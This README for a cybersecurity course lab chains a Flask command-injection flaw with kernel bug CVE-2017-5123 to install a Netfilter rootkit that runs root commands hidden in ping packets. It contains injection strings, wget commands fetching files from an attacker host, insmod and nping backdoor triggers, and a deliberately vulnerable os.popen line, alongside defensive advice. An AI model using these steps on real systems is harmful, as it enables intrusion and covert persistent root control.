# CVE-2017-5123 — Staged Attack: From Remote Access to Root Control

A cybersecurity lab project demonstrating a staged attack that chains an **OS vulnerability (CVE-2017-5123)** with an **application vulnerability (CWE-78)** to gain permanent remote root control over a target Linux system via a kernel rootkit triggered by crafted ping requests.

> **Disclaimer:** This project is strictly for educational purposes as part of a cybersecurity course. All testing was performed in isolated virtual machines. Do not use any of this material for unauthorized access.

---

## Table of Contents

- [Overview](#overview)
- [Attack Chain Summary](#attack-chain-summary)
- [Lab Environment](#lab-environment)
- [Part 1 — CVE Analysis](#part-1--cve-analysis)
- [Part 2 — Rootkit Development](#part-2--rootkit-development)
- [Part 3 — Vulnerable Web Application](#part-3--vulnerable-web-application)
- [Part 4 — Full Attack Chain](#part-4--full-attack-chain)
- [Repository Structure](#repository-structure)
- [Setup Instructions](#setup-instructions)
- [Defensive Recommendations](#defensive-recommendations)

---

## Overview

This project explores a realistic, multi-stage attack scenario where an attacker with no prior access to a target system achieves permanent remote root control. The attack leverages two distinct vulnerabilities:

1. **CWE-78 (OS Command Injection)** — A web application vulnerability that allows remote code execution as an unprivileged user, providing the attacker's initial foothold.
2. **CVE-2017-5123 (Missing Pointer Validation in waitid())** — A Linux kernel vulnerability that enables local privilege escalation from a regular user to root.

Once root access is obtained, the attacker installs a custom **Netfilter-based rootkit** as a Loadable Kernel Module (LKM). This rootkit intercepts incoming ICMP (ping) packets and executes hidden commands embedded in the packet data field, providing the attacker with a silent, persistent backdoor.

---

## Attack Chain Summary

```
ATTACKER                                        VICTIM (Ubuntu 17.10 — Kernel 4.13.0-21)
│                                                       │
│  1. Reconnaissance                                    │
│     nmap → discovers web app on port 5000             │
│                                                       │
│  2. Exploit CWE-78 (Command Injection)                │
│     Inject wget commands via web app                  │
│     → Upload rootkit.c and Makefile to /tmp/          │
│                                                       │
│  3. Remote Compilation                                │
│     Inject make command via web app                   │
│     → Compile rootkit.ko on victim                    │
│                                                       │
│  4. Privilege Escalation (CVE-2017-5123)              │
│     Exploit waitid() vulnerability                    │
│     → Escalate from uid=1000 to uid=0 (root)         │
│                                                       │
│  5. Install Rootkit                                   │
│     insmod /tmp/rootkit.ko                            │
│     → Netfilter hook registered in kernel             │
│                                                       │
│  6. Permanent Remote Root Control                     │
│     nping --data-string "CMD:whoami" victim_ip        │
│     → Command executes as root via ping               │
│                                                       │
```

---

## Lab Environment

| Component | Details |
|-----------|---------|
| Host OS | Windows 10/11 |
| Attacker | Windows Subsystem for Linux (WSL) |
| Victim VM | Ubuntu 17.10 (Artful Aardvark) on VirtualBox |
| Victim Kernel | 4.13.0-21-generic (vulnerable to CVE-2017-5123) |
| Network | Bridged Adapter (VM directly on host network) |
| Tools Used | nmap, nping, curl, Flask, GCC, make |

---

## Part 1 — CVE Analysis

### CVE-2017-5123 Overview

CVE-2017-5123 is a privilege escalation vulnerability in the Linux kernel's implementation of the `waitid()` system call. The kernel writes child process exit information into a user-provided pointer without validating that the pointer actually points to valid user-space memory. This missing check allows an attacker to pass a kernel-space address, causing the kernel to write controlled data into sensitive kernel structures such as the process credentials (`struct cred`), thereby escalating privileges to root.

| Property | Detail |
|----------|--------|
| Affected Versions | Linux kernel 4.13.0 to 4.13.6 |
| CWE | CWE-252: Unchecked Return Value |
| CAPEC | CAPEC-233: Privilege Escalation |
| Impact | Local privilege escalation to root |
| Fix | Added proper user-space pointer validation |

### Why Is an Application Vulnerability Needed?

CVE-2017-5123 is a local privilege escalation vulnerability — it requires the attacker to already have code execution on the target machine. An application vulnerability (CWE-78) provides the remote entry point, granting initial code execution as an unprivileged user. CVE-2017-5123 then escalates that access to root, enabling the installation of the rootkit.

---

## Part 2 — Rootkit Development

### Kernel Hook Type: Netfilter Hook

The rootkit uses a **Netfilter hook** delivered as a **Loadable Kernel Module (LKM)**. Netfilter is the Linux kernel framework responsible for intercepting and manipulating all network packets. Since the attack objective requires executing commands via ping (ICMP) packets, a Netfilter hook is the ideal mechanism — it intercepts every incoming packet before any application sees it.

### How the Rootkit Works

1. Registers a Netfilter hook at `NF_INET_LOCAL_IN`
2. Intercepts all incoming ICMP packets
3. Searches the packet data field for the magic prefix `CMD:`
4. Extracts the command string after `CMD:`
5. Defers execution to a kernel workqueue (prevents kernel freeze)
6. Executes the command as root via `call_usermodehelper()`
7. Output saved to `/tmp/output` via helper script

### Key Technical Decisions

| Challenge | Solution |
|-----------|----------|
| `nf_register_hook` deprecated in 4.13 | Used `nf_register_net_hook(&init_net, ...)` |
| IP protocol check failing | Used `IPPROTO_ICMP` (1) instead of `ICMP_ECHO` (8) |
| Hook not intercepting loopback | Changed from `NF_INET_PRE_ROUTING` to `NF_INET_LOCAL_IN` |
| Missing Echo Reply handling | Accept both `ICMP_ECHO` (type 8) and `ICMP_ECHOREPLY` (type 0) |
| Fragmented packet data | Added `skb_linearize()` before reading data |
| `ping -p` repeats data pattern | Switched to `nping --data-string` for clean payload |
| Kernel freeze on command execution | Used workqueue to defer execution from softirq to process context |
| Output redirection failing | Used `/tmp/exec.sh` helper script |

### Rootkit Commands

```bash
# Compile
make

# Install
sudo insmod rootkit.ko

# Verify
lsmod | grep rootkit
dmesg | tail -5

# Test (send command via ping)
sudo nping --icmp -c 1 --data-string "CMD:whoami" <target_ip>

# Check output
cat /tmp/output

# Uninstall
sudo rmmod rootkit
```

---

## Part 3 — Vulnerable Web Application

### CWE-78: OS Command Injection

A simple Flask-based "Network Ping Utility" web application that takes a hostname from the user and passes it directly to the system shell without sanitization.

### The Vulnerable Line

```python
output = os.popen("ping -c 2 " + host).read()  # VULNERABLE — no input sanitization
```

User input is directly concatenated into the shell command, allowing injection of arbitrary commands using shell metacharacters (`;`, `|`, `&&`, `` ` ``).

### Exploitation Example

```
Normal input:   google.com
Executed:       ping -c 2 google.com           ← normal behavior

Malicious input: google.com; cat /etc/passwd
Executed:        ping -c 2 google.com; cat /etc/passwd   ← command injection!
```

### Secure Alternative

```python
# SECURE — user input never touches the shell
import subprocess
output = subprocess.run(
    ["ping", "-c", "2", host],
    capture_output=True,
    text=True
).stdout
```

### Running the Web App

```bash
pip3 install flask
python3 vulnerable_app.py
# Accessible at http://<vm_ip>:5000
```

---

## Part 4 — Full Attack Chain

### Step 1 — Reconnaissance

The attacker discovers the web application and retrieves the victim's kernel version via command injection to confirm it is vulnerable to CVE-2017-5123.

```bash
# Inject via web app
google.com; uname -r
# Output: 4.13.0-21-generic (vulnerable)
```

### Step 2 — Delivery

The attacker serves `rootkit.c` and `Makefile` from their own HTTP server and uses the command injection vulnerability to force the victim to download them.

```bash
# Attacker serves files
python3 -m http.server 8080

# Inject download commands via web app
google.com; wget http://<attacker_ip>:8080/rootkit.c -O /tmp/rootkit.c
google.com; wget http://<attacker_ip>:8080/Makefile -O /tmp/Makefile
```

### Step 3 — Remote Compilation

The attacker compiles the rootkit directly on the victim machine using the victim's own kernel headers.

```bash
# Inject via web app
google.com; cd /tmp && make -C /lib/modules/4.13.0-21-generic/build M=/tmp modules 2>&1
```

### Step 4 — Privilege Escalation + Installation

The attacker exploits CVE-2017-5123 to escalate to root, then loads the rootkit into the kernel.

```bash
# In a real attack: execute CVE-2017-5123 exploit first
# Then load rootkit as root
google.com; sudo insmod /tmp/rootkit.ko
```

### Step 5 — Action on Objectives

The attacker sends crafted ping requests to execute commands as root on the victim.

```bash
# Send magic ping
sudo nping --icmp -c 1 --data-string "CMD:touch /tmp/pwned" <victim_ip>

# Verify via web app
google.com; ls -la /tmp/pwned
# Output: -rw-rw-rw- 1 root root 0 ... /tmp/pwned (owned by root!)
```

---

## Repository Structure

```
.
├── README.md               # This file
├── rootkit.c                # Netfilter-based LKM rootkit (final version)
├── Makefile                 # Kernel module compilation instructions
├── vulnerable_app.py        # Flask web app with CWE-78 vulnerability
└── exec.sh                  # Helper script for rootkit output capture
```

---

## Setup Instructions

### 1. Create Victim VM

- Install Ubuntu 17.10 in VirtualBox
- Verify kernel: `uname -r` → `4.13.0-21-generic`
- Do NOT update the system
- Set network to Bridged Adapter

### 2. Install Dependencies on VM

```bash
# Update repositories (use old-releases for Ubuntu 17.10)
sudo nano /etc/apt/sources.list
# Replace with: deb http://old-releases.ubuntu.com/ubuntu/ artful main restricted universe multiverse
sudo apt-get update

# Install build tools
sudo apt-get install build-essential linux-headers-$(uname -r) -y

# Install Python and Flask
sudo apt-get install python3-pip -y
pip3 install flask

# Install nmap (for nping)
sudo apt-get install nmap -y

# Install SSH
sudo apt-get install openssh-server -y
```

### 3. Create Helper Script

```bash
echo '#!/bin/bash' > /tmp/exec.sh
echo 'eval "$1" > /tmp/output 2>&1' >> /tmp/exec.sh
chmod 777 /tmp/exec.sh
```

### 4. Run the Web App

```bash
python3 vulnerable_app.py
```

---

## Defensive Recommendations

| Attack Step | Defense |
|-------------|---------|
| Command Injection (CWE-78) | Use `subprocess.run()` with argument lists instead of `os.popen()` with string concatenation. Validate and sanitize all user input. |
| CVE-2017-5123 | Update the kernel to version 4.13.7 or later. Apply security patches regularly. |
| Rootkit Installation | Enable Secure Boot to prevent unsigned kernel modules. Use kernel module signing. |
| ICMP Backdoor | Monitor and filter ICMP traffic. Use IDS/IPS systems to detect anomalous ping payloads. |
| General | Apply the principle of least privilege. Run web applications in sandboxed environments. Implement Web Application Firewalls (WAF). |

---

## Tools and Technologies

- **VirtualBox** — Virtual machine hypervisor
- **Ubuntu 17.10** — Vulnerable target operating system
- **Flask** — Python web framework for the vulnerable application
- **Netfilter** — Linux kernel packet filtering framework
- **nping** — Network packet generation tool (part of nmap)
- **GCC/Make** — Compilation toolchain for kernel modules
- **WSL** — Windows Subsystem for Linux (attacker environment)

---

## References

- [CVE-2017-5123 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2017-5123)
- [CWE-78 — OS Command Injection](https://cwe.mitre.org/data/definitions/78.html)
- [Linux Kernel Netfilter Documentation](https://www.kernel.org/doc/html/latest/networking/netfilter.html)
- [Loadable Kernel Module Programming Guide](https://tldp.org/LDP/lkmpg/2.6/html/)

---

## License

This project is for **educational purposes only**. It was developed as part of a cybersecurity course to understand system and application vulnerabilities. Unauthorized use of these techniques against systems you do not own or have permission to test is illegal and unethical.
